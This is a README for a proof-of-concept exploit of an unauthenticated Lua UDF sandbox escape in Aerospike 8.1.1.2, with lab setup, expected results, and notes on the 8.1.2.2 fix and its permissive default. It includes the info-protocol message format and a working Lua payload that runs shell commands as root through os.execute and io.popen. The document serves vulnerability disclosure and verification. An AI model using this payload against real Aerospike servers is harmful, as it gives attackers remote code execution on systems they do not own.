# Aerospike CVE-2026-55756 — Lua UDF sandbox escape PoC (8.1.1.2 → 8.1.2.2)

Self-contained PoC for **CVE-2026-55756** (GHSA-6xcw-p55g-prjw, AS-2026-005):
`create_state()` / `validate()` in `modules/mod-lua/src/main/mod_lua.c` called
`luaL_openlibs()` without a sandbox, so an uploaded Lua UDF can use `os`, `io`,
`debug`, `load*` and `package.loadlib`. On Community Edition the UDF is
uploaded with the unauthenticated info command `udf-put` on TCP/3000 and the
code runs as the `asd` user (root in the official image).

One unauthenticated TCP connection is enough: the payload's top-level
statements run **during validation**, before any record UDF is invoked.

## Quick start

```sh
./verify.sh            # build, start, trigger, write result.json
KEEP=1 ./verify.sh     # leave the stack up for inspection
```

Requires docker (compose v2) and python3. The first run pulls the two
digest-pinned `aerospike/aerospike-server` base images plus the small
`alpine/socat` sidecar image; `expected/` is rewritten on every run as
`.txt` files.

The stack is deliberately hostile-target hardened: the three Aerospike nodes
sit on an `internal: true` bridge with **no route out** (verified: a shell in a
target gets `Network is unreachable` for both the host gateway and the
internet), every container drops all capabilities (only `DAC_OVERRIDE` is added
back for `asd`, which must write the UDF directory it does not own), sets
`no-new-privileges`, and is bounded by `mem_limit: 2g`, `cpus: 2` and
`pids_limit: 512`. No container mounts the host filesystem or the docker
socket, and none runs privileged. The only host-visible ports are three
ephemeral ones bound to `127.0.0.1` on a socat sidecar that forwards them to
the offline network; the targets themselves never have a published port.

## Expected result

```
[+] PASS: unauth os.execute/io.popen through udf-put on 8.1.1.2;
    refused by 8.1.2.2 with mod-lua { allow-unsafe-lua false }
```

| Target | Config | `udf-put` | `udf-get rce_os_exec.lua` |
|---|---|---|---|
| **vulnerable** 8.1.1.2 | stock (no `mod-lua` stanza) | `ok` | `type=LUA;content=<b64 "0">` → `0` |
| **fixed** 8.1.2.2 | `mod-lua { allow-unsafe-lua false }` | `error=compile_error` `attempt to index a nil value (global 'io')` | `error=not_found` |
| **fixed-stock** 8.1.2.2 | default Lua policy (no `mod-lua` stanza) | `ok` | `0` (caveat: permissive default) |

Additional fixed-side check: `udf-put:filename=native.so` returns
`error=unsafe_lua_disabled` (the 8.1.2.2 allowlist), while 8.1.1.2 stores the
native blob and registers it as a UDF.

## The trigger

`poc.py` speaks the Aerospike info protocol directly:

```
header: version(1)=2 | type(1)=1 | body-size(6, big-endian)
body:   "udf-put:filename=poc.lua;content-len=<b64 len>;content=<base64>\n"
```

The uploaded Lua (see `PAYLOAD` in `poc.py`) is:

```lua
local uid = io.popen("id -u"):read("*a"):gsub("%s+$", "")
os.execute("id -u > /opt/aerospike/usr/udf/lua/rce_os_exec.lua")
local f = assert(io.open("/opt/aerospike/usr/udf/lua/rce_io_popen.lua", "w"))
f:write(uid .. "\n")
f:close()
function hello(rec) return 1 end
```

`udf-get:filename=rce_os_exec.lua` reads the marker straight from the UDF
directory, so the command output is returned over the same unauthenticated
channel — no `docker exec`, no record write, no client library. Both
`os.execute()` and `io.popen()` are exercised; both return `0` (root).

## Files

| Path | Purpose |
|---|---|
| `Dockerfile` | target image: official digest-pinned Aerospike CE image + the three configs |
| `docker-compose.yml` | hardened stack: three offline single-node servers, the socat port sidecar, resource limits |
| `target/aerospike-vulnerable.conf` | stock 8.1.1.2 shape, no `mod-lua` stanza |
| `target/aerospike-hardened.conf` | 8.1.2.2 with `mod-lua { allow-unsafe-lua false }` |
| `target/aerospike-default-lua.conf` | 8.1.2.2 with the default (permissive) Lua policy |
| `poc.py` | info-protocol client, payload, observations, `result.json` emitter |
| `verify.sh` | deterministic orchestration; non-zero exit on FAIL |
| `fix-aerospike-udf-sandbox.patch` | upstream fix (server side of commit `0dbbf31`) |
| `expected/*.txt` | captured server logs and verifier transcript (`.txt`, not `.log`, so `publish.py` keeps them) |
| `result.json` | structured observations, normalized evidence + `evidence_digest` |
| `analysis.md` | root cause, fix, reachability, caveats |

## Notes and caveats

- The vulnerable code lives in the **mod-lua** submodule, whose repository is
  not public, so the PoC uses the official pinned container images instead of
  building the server from source. Images:
  `aerospike/aerospike-server:8.1.1.2`
  (`sha256:9fab3e95d4eb…`) and `:8.1.2.2` (`sha256:a2d949adff34…`).
- Upgrading to a fixed release line **before 8.2.0.0 is not sufficient**:
  `allow-unsafe-lua` keeps its legacy permissive default, and the server only
  logs a warning. The `fixed-stock` service (fixed build, same config shape as
  the vulnerable target) demonstrates this (still RCE). `8.2.0.0` and later
  default to hardened mode.
- Community Edition has no authentication. Enterprise/Federal require the
  `udf-admin` privilege (`PERM_UDF_ADMIN`) for `udf-put`.
- Hardened mode also rejects native modules and precompiled bytecode, so
  existing UDFs that rely on those must be audited before enabling it.
- Fixed-side coverage is the `udf-put`/`validate()` path plus the `.lua`
  filename allowlist. `create_state()` under record-UDF invocation is not
  independently exercised, and the `native.so` result shows acceptance and
  registration (or refusal), not a successful `package.loadlib()` load.
- The PoC is a single-node, target-only lab. Do not run it against systems you
  do not own.

## References

- Signal: <https://vulnz.watch/v/3123>
- Advisory: <https://github.com/aerospike/aerospike-server/security/advisories/GHSA-6xcw-p55g-prjw>
- CVE record: <https://www.cve.org/CVERecord?id=CVE-2026-55756>
- Bulletin: <https://aerospike.com/docs/database/release/security-bulletins/#as-2026-005>
- Fix commit: `0dbbf31981d9ef8f3f0b2c4a5a3008e30e3b9afb` (AER-6914)
